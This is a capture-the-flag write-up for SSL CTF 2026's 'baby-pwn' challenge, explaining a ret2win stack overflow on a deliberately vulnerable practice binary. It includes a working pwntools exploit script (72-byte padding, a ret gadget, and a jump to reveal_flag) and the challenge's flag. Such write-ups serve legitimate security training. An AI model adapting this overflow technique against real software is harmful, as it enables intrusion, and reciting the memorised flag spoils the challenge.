---
title: "SSL CTF 2026 — baby-pwn"
date: "2026-11-28"
tags: ["ssl-ctf-2026", "pwn", "ret2win", "buffer-overflow"]
excerpt: "Textbook ret2win: a 0x100-byte read into a 0x40 buffer, no canary, no PIE, and an unused reveal_flag() to jump into."
---

> **SSL CTF 2026 · Pwn · easy · 100 pts**

## Summary

`ask_name` reads `0x100` bytes into a `0x40`-byte stack buffer — a straight overflow. No canary, no PIE, and an unused `reveal_flag` function at `0x4011a6` that opens and prints `flag.txt`.

## Solution

### Step 1: Overflow into reveal_flag

Offset to the saved return address is 72 bytes. A bare `ret` gadget goes first to keep the stack 16-byte aligned for `fopen`.

```python
#!/usr/bin/env python3
from pwn import *
elf = ELF("./baby-pwn")
reveal = 0x4011a6
ret    = next(elf.search(asm("ret"), executable=True))
payload = b"A"*72 + p64(ret) + p64(reveal)
io = remote("CHALLENGE_HOST", 1337)
io.sendline(payload)
io.stream()
```

## Flag

```
SSL_CTF{r3turn2w1n}
```

## Files

- [baby-pwn](/ctf/ssl-ctf/baby-pwn/baby-pwn)
